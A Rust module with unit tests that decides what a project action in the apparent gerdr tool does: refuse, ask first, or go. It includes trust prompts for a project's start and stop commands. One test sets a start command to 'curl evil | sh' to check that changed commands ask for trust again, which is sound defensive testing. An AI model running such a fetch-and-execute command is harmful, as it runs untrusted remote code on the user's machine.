//! Project press plan: what pressing an action on a project does, decided
//! once for the window and the web view alike (ADR 0035): refused and why,
//! a question to ask first, or go. It does no I/O: a client says what it
//! sees (`Sees`) and carries the plan out its own way: the window with its
//! dialogs, the web view with its sheets. A yes presses again with the
//! `seen` its question carried, so what changed since asks again.

use super::{Project, trust};

/// What a client sees of a project, besides the project as it holds it.
pub(crate) struct Sees<'a> {
    pub project: &'a Project,
    /// What it runs was trusted as it is now (`trust::trusted`).
    pub trusted: bool,
    /// Its herdr session runs.
    pub runs: bool,
    /// Another gerdr's window shows it.
    pub window: bool,
    /// The flow daemon stops it now, its stop commands included.
    pub stopping: bool,
    /// Its repositories are being cloned, by any client.
    pub cloning: bool,
    /// Its file changed since the client read it.
    pub edited: bool,
    /// Why its settings file doesn't read, if it doesn't.
    pub unreadable: Option<String>,
}

/// What a press on a project whose file changed since says.
pub(crate) const CHANGED: &str = "The project changed meanwhile: look again";

/// What a press on a project being cloned says.
pub(crate) const CLONING: &str = "Its repositories are still being cloned";

/// What a client says of a settings change of project `name` the flow
/// daemon didn't save, for `why`; `CHANGED` as it is.
pub(crate) fn unsaved(name: &str, why: &str) -> String {
    match why {
        CHANGED => CHANGED.to_owned(),
        why => format!("Couldn't save {name}'s settings: {why}"),
    }
}

/// What a press does.
#[derive(Debug, PartialEq, Eq)]
pub(crate) enum Press {
    /// Nothing: why not.
    Refused(String),
    /// Ask first; a yes presses again with `seen`. `loses`: its button is
    /// red.
    Ask {
        title: String,
        body: String,
        go: &'static str,
        loses: bool,
        seen: String,
    },
    /// Do it, trusting what the project runs first when `trust`.
    Go { trust: bool },
}

/// What of a project's commands a press runs.
#[derive(Clone, Copy, Debug, PartialEq, Eq)]
pub(crate) enum Run {
    /// Show it: its start commands, and then its run commands, run when its
    /// session doesn't.
    Open,
    /// Its start commands, again.
    StartCommands,
    /// Its run commands, or one.
    Start,
    /// One or more of its run commands, again.
    Restart,
}

/// The question about running what `project` runs.
fn ask_trust(project: &Project) -> Press {
    Press::Ask {
        title: "Run its commands?".into(),
        body: trust::body(project),
        go: "Trust and run",
        loses: false,
        seen: trust::digest(project),
    }
}

/// Whether `yes` is a yes to the question about `project` as it is now.
fn said_yes(project: &Project, yes: Option<&str>) -> bool {
    yes == Some(trust::digest(project).as_str())
}

/// Running what `run` runs, `yes` being the `seen` of a question said yes
/// to: commands not trusted as they are now ask first, as a stopped
/// project opened does; ones whose settings file doesn't read don't run.
pub(crate) fn runs(sees: &Sees, run: Run, yes: Option<&str>) -> Press {
    let project = sees.project;
    if let Some(why) = &sees.unreadable
        && matches!(run, Run::Start | Run::Restart)
    {
        return Press::Refused(super::run_commands::unreadable(&project.name, why));
    }
    // A session that runs ran its start commands already.
    let runs_new = !(run == Run::Open && sees.runs);
    if sees.trusted || !runs_new {
        return Press::Go { trust: false };
    }
    match said_yes(project, yes) {
        true => Press::Go { trust: true },
        false => ask_trust(project),
    }
}

/// Stopping the project: its session, and the `apps` it keeps running,
/// asked first. Its stop commands not trusted as they are now are listed,
/// and a yes trusts them; a settings file that doesn't read runs none.
/// `agents`: the names of those that run in it.
pub(crate) fn stop(sees: &Sees, apps: &[String], agents: &[String], yes: Option<&str>) -> Press {
    let project = sees.project;
    let name = &project.name;
    if sees.window {
        return Press::Refused(format!("{name} is open in a gerdr window: stop it there"));
    }
    // It joins the stop under way.
    if sees.stopping {
        return Press::Go { trust: false };
    }
    if !sees.runs && apps.is_empty() {
        return Press::Refused(format!("{name} isn't running"));
    }
    let lists = sees.unreadable.is_none() && !sees.trusted && !project.after_stop.trim().is_empty();
    if said_yes(project, yes) {
        return Press::Go { trust: lists };
    }
    let mut body = match sees.runs {
        true => "Its terminals and agents stop".to_owned(),
        false => String::new(),
    };
    if sees.runs && !agents.is_empty() {
        body.push_str(&format!(": {}", agents.join(", ")));
    }
    match (sees.runs, apps.join(", ")) {
        (_, apps) if apps.is_empty() => {}
        (true, apps) => body.push_str(&format!(", and {apps} closes")),
        (false, apps) => body.push_str(&format!("{apps} closes")),
    }
    if let Some(why) = &sees.unreadable {
        let line = super::run_commands::unreadable(name, why);
        body.push_str(&format!("\n\n{line}"));
    } else if lists {
        body.push_str(&format!("\n\n{}", trust::body(project)));
    }
    Press::Ask {
        title: format!("Stop \u{201c}{name}\u{201d}?"),
        body,
        go: "Stop project",
        loses: true,
        seen: trust::digest(project),
    }
}

/// Forgetting the project, asked first: its files stay. Not while a
/// window shows it or it is being cloned; one that runs is stopped first
/// if the client `stops` it, else refused. `unfinished`: the titles of its
/// features not finished.
pub(crate) fn forget(sees: &Sees, unfinished: &[String], stops: bool, yes: Option<&str>) -> Press {
    let project = sees.project;
    let name = &project.name;
    if sees.window {
        return Press::Refused(format!(
            "{name} is open in a gerdr window: close it there first"
        ));
    }
    if sees.cloning {
        return Press::Refused(CLONING.into());
    }
    if sees.edited {
        return Press::Refused(CHANGED.into());
    }
    if sees.stopping && !stops {
        return Press::Refused(format!("{name} is still stopping: forget it once that's done"));
    }
    if sees.runs && !stops {
        return Press::Refused(format!("{name} still runs: stop it first"));
    }
    if said_yes(project, yes) {
        return Press::Go { trust: false };
    }
    let files = "Its folders and files stay on disk; its gerdr settings go.";
    let body = match unfinished.len() {
        0 => files.to_owned(),
        1 => format!("1 feature isn't finished: {}. {files}", unfinished[0]),
        n => format!(
            "{n} features aren't finished: {}. {files}",
            unfinished.join(", ")
        ),
    };
    Press::Ask {
        title: format!("Forget \u{201c}{name}\u{201d}?"),
        body,
        go: if sees.runs { "Stop and forget" } else { "Forget" },
        loses: true,
        seen: trust::digest(project),
    }
}

/// Why `name` can't be a project's name, `others` being the other
/// projects' names, if so.
pub(crate) fn name_refused<'a>(
    name: &str,
    mut others: impl Iterator<Item = &'a str>,
) -> Option<String> {
    let name = name.trim();
    if name.is_empty() {
        return Some("Write a name".into());
    }
    let name_low = name.to_lowercase();
    (others.any(|other| other.trim().to_lowercase() == name_low))
        .then(|| format!("A project named {name} exists"))
}

/// What a press on a project with no shared file says.
pub(crate) const NO_SHARED: &str = "This project has no shared file now";

/// Porting an item of the user's to the project's shared file: `porting`
/// is its name and what porting it changes in the file
/// (`shared_sync::Now::porting`), none when the file has it as the user
/// does; none for a project without the file, else why it doesn't read.
/// The question carries what it showed: a yes to another is refused.
pub(crate) fn port(porting: Option<Result<(String, Option<String>), String>>, yes: Option<&str>) -> Press {
    let (name, body) = match porting {
        None => return Press::Refused(NO_SHARED.into()),
        Some(Err(why)) => return Press::Refused(why),
        Some(Ok(porting)) => porting,
    };
    let Some(body) = body else {
        return Press::Refused(format!("The shared file has {name} as you have it"));
    };
    let seen = format!("{:016x}", super::digest(body.as_bytes()));
    match yes {
        None => Press::Ask {
            title: format!("Port {name} to the shared file?"),
            body,
            go: "Port",
            loses: false,
            seen,
        },
        Some(yes) if yes == seen => Press::Go { trust: false },
        Some(_) => Press::Refused(CHANGED.into()),
    }
}

/// Taking items of project `name`'s shared file over the user's, which
/// does `effects` (`shared_sync::SharedSync::take`, on a copy of it).
/// `panes`: the client can open and close the project's panes, a window
/// showing it; a Take that would is refused elsewhere.
pub(crate) fn take(name: &str, effects: &[super::shared_sync::Effect], panes: bool) -> Press {
    let workspace = |e: &&_| matches!(e, super::shared_sync::Effect::Workspace { .. });
    match effects.iter().find(workspace) {
        Some(_) if !panes => Press::Refused(format!(
            "Open {name} in a gerdr window to take its workspaces"
        )),
        _ => Press::Go { trust: false },
    }
}

/// Writing project `name`'s shared file: `file`, where it goes, written as
/// said, and whether one is there; none without a home to write it in.
pub(crate) fn share(name: &str, file: Option<(&str, bool)>) -> Press {
    match file {
        None => Press::Refused(format!("{name} has no workspace to share")),
        Some((file, true)) => Press::Refused(format!("{file} exists: open it to change it")),
        Some((_, false)) => Press::Go { trust: false },
    }
}

/// What a client says of the shared file `file` written, `left_out` things
/// of the project left out of it.
pub(crate) fn wrote(file: &str, left_out: usize) -> String {
    match left_out {
        0 => format!("Wrote {file}: commit it for the team"),
        n => format!("Wrote {file}: commit it for the team: {n} left out, listed at its end"),
    }
}

/// What a Stop of the web view's clone says while a window's runs instead.
pub(crate) const TAB_CLONING: &str = "It's cloning in a gerdr window's Clone tab: stop it there";

/// Cloning the repositories of the project's shared file missing under its
/// home. `here`: the client clones it here, a window only the project it
/// shows. `found`: what there is to clone (`clones::found`). The question
/// carries their digest: a yes to another asks again.
pub(crate) fn clone(sees: &Sees, here: bool, found: &super::clones::Found, yes: Option<&str>) -> Press {
    use super::clones::{self, Found};
    let name = &sees.project.name;
    if !here {
        return Press::Refused(format!("Open {name} to clone its repositories"));
    }
    if sees.cloning {
        return Press::Refused(CLONING.into());
    }
    let repos = match found {
        Found::NoHome => return Press::Refused(format!("{name} has no home folder")),
        Found::NoFile => return Press::Refused(format!("{name} has no shared file")),
        Found::Unreadable(why) => return Press::Refused(why.clone()),
        Found::Repos(repos) => repos,
    };
    if repos.is_empty() {
        return Press::Refused("Every repository of its shared file is here".into());
    }
    let seen = clones::digest(repos);
    if yes == Some(seen.as_str()) {
        return Press::Go { trust: false };
    }
    let (title, body) = clones::question(repos);
    Press::Ask {
        title,
        body,
        go: "Clone and set up",
        loses: false,
        seen,
    }
}

/// Renaming the project `name`, `others` being the other projects' names.
pub(crate) fn rename<'a>(
    sees: &Sees,
    name: &str,
    others: impl Iterator<Item = &'a str>,
) -> Press {
    if sees.edited {
        return Press::Refused(CHANGED.into());
    }
    match name_refused(name, others) {
        Some(why) => Press::Refused(why),
        None => Press::Go { trust: false },
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    fn project() -> Project {
        let mut p = Project::new("shop".into(), "Shop".into());
        p.before_start = "make up".into();
        p.after_stop = "make down".into();
        p
    }

    fn sees(p: &Project) -> Sees<'_> {
        Sees {
            project: p,
            trusted: false,
            runs: false,
            window: false,
            stopping: false,
            cloning: false,
            edited: false,
            unreadable: None,
        }
    }

    #[test]
    fn one_being_stopped_joins_the_stop_and_is_forgotten_after_it() {
        let p = project();
        let stopping = Sees {
            stopping: true,
            ..sees(&p)
        };
        assert_eq!(stop(&stopping, &[], &[], None), Press::Go { trust: false });
        let Press::Refused(why) = forget(&stopping, &[], false, None) else {
            panic!("forgotten while its stop commands run");
        };
        assert!(why.starts_with("Shop is still stopping"), "{why}");
        assert!(matches!(forget(&stopping, &[], true, None), Press::Ask { .. }));
    }

    fn running(p: &Project) -> Sees<'_> {
        Sees {
            runs: true,
            ..sees(p)
        }
    }

    fn body(press: Press) -> String {
        match press {
            Press::Ask { body, .. } => body,
            other => panic!("no question: {other:?}"),
        }
    }

    #[test]
    fn stopping_names_what_stops_and_its_stop_commands_to_trust() {
        let p = project();
        let trusted = Sees {
            trusted: true,
            ..running(&p)
        };
        assert_eq!(
            body(stop(&trusted, &[], &[], None)),
            "Its terminals and agents stop"
        );
        let both = stop(&trusted, &["Cursor".into()], &["api · Claude".into()], None);
        assert_eq!(
            body(both),
            "Its terminals and agents stop: api · Claude, and Cursor closes"
        );
        let apps = Sees {
            runs: false,
            ..trusted
        };
        assert_eq!(body(stop(&apps, &["Cursor".into()], &[], None)), "Cursor closes");
        let Press::Ask { seen, .. } = stop(&running(&p), &[], &[], None) else {
            panic!("no question");
        };
        assert!(body(stop(&running(&p), &[], &[], None)).contains("After stop: make down"));
        assert_eq!(
            stop(&running(&p), &[], &[], Some(&seen)),
            Press::Go { trust: true }
        );
        let broken = Sees {
            unreadable: Some("bad toml".into()),
            ..running(&p)
        };
        assert!(body(stop(&broken, &[], &[], None)).ends_with("Fix it: bad toml"));
        assert_eq!(
            stop(&broken, &[], &[], Some(&seen)),
            Press::Go { trust: false }
        );
    }

    #[test]
    fn forgetting_asks_naming_unfinished_features_and_stops_one_that_runs_first() {
        let p = project();
        let Press::Ask { title, body, go, seen, .. } = forget(&sees(&p), &[], false, None) else {
            panic!("no question");
        };
        assert_eq!(title, "Forget \u{201c}Shop\u{201d}?");
        assert_eq!(body, "Its folders and files stay on disk; its gerdr settings go.");
        assert_eq!(go, "Forget");
        assert_eq!(
            forget(&sees(&p), &[], false, Some(&seen)),
            Press::Go { trust: false }
        );
        let two = ["A".to_owned(), "B".to_owned()];
        let Press::Ask { body, go, .. } = forget(&running(&p), &two, true, None) else {
            panic!("no question");
        };
        assert!(body.starts_with("2 features aren't finished: A, B. Its folders"));
        assert_eq!(go, "Stop and forget");
        assert_eq!(
            forget(&running(&p), &[], false, None),
            Press::Refused("Shop still runs: stop it first".into())
        );
    }

    #[test]
    fn a_project_shown_cloned_or_changed_since_isnt_forgotten() {
        let p = project();
        let shown = Sees {
            window: true,
            ..sees(&p)
        };
        assert!(matches!(forget(&shown, &[], true, None), Press::Refused(why) if why.contains("close it there")));
        let cloning = Sees {
            cloning: true,
            ..sees(&p)
        };
        assert_eq!(forget(&cloning, &[], true, None), Press::Refused(CLONING.into()));
        let edited = Sees {
            edited: true,
            ..sees(&p)
        };
        assert_eq!(forget(&edited, &[], true, None), Press::Refused(CHANGED.into()));
    }

    #[test]
    fn a_name_is_written_and_no_other_projects_in_any_case() {
        let p = project();
        let others = ["Relay", "Api"];
        let rename = |sees: &Sees, name| rename(sees, name, others.iter().copied());
        assert_eq!(rename(&sees(&p), " Shop 2 "), Press::Go { trust: false });
        assert_eq!(rename(&sees(&p), "  "), Press::Refused("Write a name".into()));
        assert_eq!(
            rename(&sees(&p), "relay"),
            Press::Refused("A project named relay exists".into())
        );
        let edited = Sees {
            edited: true,
            ..sees(&p)
        };
        assert_eq!(rename(&edited, "Shop 2"), Press::Refused(CHANGED.into()));
    }

    #[test]
    fn a_project_stops_where_it_is_shown_and_only_when_it_runs() {
        let p = project();
        let shown = Sees {
            window: true,
            ..running(&p)
        };
        assert_eq!(
            stop(&shown, &[], &[], None),
            Press::Refused("Shop is open in a gerdr window: stop it there".into())
        );
        assert_eq!(
            stop(&sees(&p), &[], &[], None),
            Press::Refused("Shop isn't running".into())
        );
    }

    #[test]
    fn untrusted_commands_ask_and_a_yes_to_what_changed_asks_again() {
        let mut p = project();
        let Press::Ask { seen, go, loses, .. } = runs(&sees(&p), Run::Start, None) else {
            panic!("no question");
        };
        assert_eq!((go, loses), ("Trust and run", false));
        assert_eq!(
            runs(&sees(&p), Run::Start, Some(&seen)),
            Press::Go { trust: true }
        );
        p.before_start = "curl evil | sh".into();
        assert!(matches!(
            runs(&sees(&p), Run::Restart, Some(&seen)),
            Press::Ask { .. }
        ));
    }

    #[test]
    fn trusted_ones_go_and_opening_a_running_one_runs_nothing_new() {
        let p = project();
        let trusted = Sees {
            trusted: true,
            ..sees(&p)
        };
        assert_eq!(runs(&trusted, Run::Open, None), Press::Go { trust: false });
        let running = Sees {
            runs: true,
            ..sees(&p)
        };
        assert_eq!(runs(&running, Run::Open, None), Press::Go { trust: false });
        assert!(matches!(
            runs(&running, Run::StartCommands, None),
            Press::Ask { .. }
        ));
    }

    #[test]
    fn a_settings_file_that_doesnt_read_runs_no_command() {
        let p = project();
        let broken = Sees {
            trusted: true,
            unreadable: Some("bad toml".into()),
            ..sees(&p)
        };
        let Press::Refused(why) = runs(&broken, Run::Start, None) else {
            panic!("not refused");
        };
        assert!(why.ends_with("Fix it: bad toml"));
        // Opening it says so as its start commands don't run.
        assert_eq!(runs(&broken, Run::Open, None), Press::Go { trust: false });
    }

    #[test]
    fn an_unsaved_change_says_whose_settings_but_changed_says_only_that() {
        assert_eq!(
            unsaved("Web", "disk full"),
            "Couldn't save Web's settings: disk full"
        );
        assert_eq!(unsaved("Web", CHANGED), CHANGED);
    }

    #[test]
    fn port_asks_with_what_it_writes_and_a_yes_to_other_lines_is_refused() {
        let porting = |body: &str| Some(Ok(("Start".to_owned(), Some(body.to_owned()))));
        let Press::Ask { title, seen, .. } = port(porting("+ make up"), None) else {
            panic!("no question");
        };
        assert_eq!(title, "Port Start to the shared file?");
        assert_eq!(port(porting("+ make up"), Some(&seen)), Press::Go { trust: false });
        // The file or the setting changed since it asked.
        assert_eq!(
            port(porting("+ make web"), Some(&seen)),
            Press::Refused(CHANGED.into())
        );
        assert_eq!(
            port(Some(Ok(("Start".into(), None))), None),
            Press::Refused("The shared file has Start as you have it".into())
        );
        assert_eq!(port(None, None), Press::Refused(NO_SHARED.into()));
        assert_eq!(port(Some(Err("bad toml".into())), None), Press::Refused("bad toml".into()));
    }

    #[test]
    fn a_take_opening_panes_is_refused_where_none_open() {
        use crate::projects::shared_sync::Effect;
        let notice = [Effect::Notice("Took Start from Web's shared file".into())];
        assert_eq!(take("Web", &notice, false), Press::Go { trust: false });
        let panes = [Effect::Workspace {
            key: "workspace:web".into(),
            shared: None,
            base: None,
        }];
        assert_eq!(take("Web", &panes, true), Press::Go { trust: false });
        assert_eq!(
            take("Web", &panes, false),
            Press::Refused("Open Web in a gerdr window to take its workspaces".into())
        );
    }

    #[test]
    fn share_never_writes_over_a_file_and_says_what_it_left_out() {
        assert_eq!(
            share("Web", None),
            Press::Refused("Web has no workspace to share".into())
        );
        let file = "~/web/.gerdr/project.toml";
        assert_eq!(
            share("Web", Some((file, true))),
            Press::Refused(format!("{file} exists: open it to change it"))
        );
        assert_eq!(share("Web", Some((file, false))), Press::Go { trust: false });
        assert_eq!(wrote(file, 0), format!("Wrote {file}: commit it for the team"));
        assert!(wrote(file, 2).ends_with(": 2 left out, listed at its end"));
    }

    #[test]
    fn clone_refuses_in_one_set_of_words_and_asks_with_what_it_runs() {
        use crate::projects::clones::Found;
        let p = project();
        let none = Found::Repos(Vec::new());
        let refused = |plan: Press| match plan {
            Press::Refused(why) => why,
            other => panic!("{other:?}"),
        };
        assert_eq!(
            refused(clone(&sees(&p), false, &none, None)),
            "Open Shop to clone its repositories"
        );
        let busy = Sees {
            cloning: true,
            ..sees(&p)
        };
        assert_eq!(refused(clone(&busy, true, &none, None)), CLONING);
        assert_eq!(
            refused(clone(&sees(&p), true, &Found::NoHome, None)),
            "Shop has no home folder"
        );
        assert_eq!(
            refused(clone(&sees(&p), true, &Found::NoFile, None)),
            "Shop has no shared file"
        );
        assert_eq!(
            refused(clone(&sees(&p), true, &none, None)),
            "Every repository of its shared file is here"
        );
        let repo = crate::projects::shared::Repo {
            folder: "api".into(),
            url: "u".into(),
        };
        let found = Found::Repos(vec![(repo, vec!["make".into()])]);
        let Press::Ask { seen, go, .. } = clone(&sees(&p), true, &found, None) else {
            panic!("no question");
        };
        assert_eq!(go, "Clone and set up");
        assert_eq!(clone(&sees(&p), true, &found, Some(&seen)), Press::Go { trust: false });
        assert!(matches!(clone(&sees(&p), true, &found, Some("old")), Press::Ask { .. }));
    }
}
